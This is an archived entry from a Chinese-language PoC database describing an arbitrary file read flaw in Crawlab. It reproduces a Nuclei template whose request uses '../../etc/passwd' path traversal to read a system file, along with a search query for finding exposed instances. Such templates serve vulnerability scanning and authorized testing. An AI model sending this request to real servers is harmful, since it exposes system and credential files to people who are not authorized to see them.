---
title: 'crawlab-lfi: Crawlab - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Crawlab
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/crawlab-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Hw3mjrjeVnMZzl93u14netYIq9V4eFhFJvA11ebgggkOdSejzAKfXX1IR9ziHiFFvLAY6XRakd4w-2oW1g
references:
- https://s4e.io/tools/crawlab-arbitrary-file-read
- https://github.com/D-Haiming/gobypoc/blob/main/Crawlab-Arbitrary-File-Read.json
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Crawlab-Arbitrary-File-Read.json
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/crawlab-team/crawlab
- https://docs.crawlab.cn/
---

# crawlab-lfi: Crawlab - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Hw3mjrjeVnMZzl93u14netYIq9V4eFhFJvA11ebgggkOdSejzAKfXX1IR9ziHiFFvLAY6XRakd4w-2oW1g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Crawlab
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Crawlab is vulnerable to arbitrary file read.

## PoC

```yaml
id: crawlab-lfi

info:
  name: Crawlab - Arbitrary File Read
  author: pussycat0x
  severity: high
  description: Crawlab is vulnerable to arbitrary file read.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Crawlab%20file%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="Crawlab"
  tags: crawlab,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/file?path=../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"
          - "data\":\""
          - "error\":"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b627893f1d4a6faa336417e86b280c714bb40e2605bcbf85c609df28c66c31d3022100d97dcf4beefdc0f7f922cf4be898450ca59d90b2a9233b126b0667a898c4f3c2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crawlab-lfi-crawlab-arbitrary-file-read.yaml`](../../pocs/2025/2025_crawlab-lfi-crawlab-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/crawlab-lfi.yaml
- https://s4e.io/tools/crawlab-arbitrary-file-read
- https://github.com/D-Haiming/gobypoc/blob/main/Crawlab-Arbitrary-File-Read.json
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Crawlab-Arbitrary-File-Read.json
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/crawlab-team/crawlab
- https://docs.crawlab.cn/
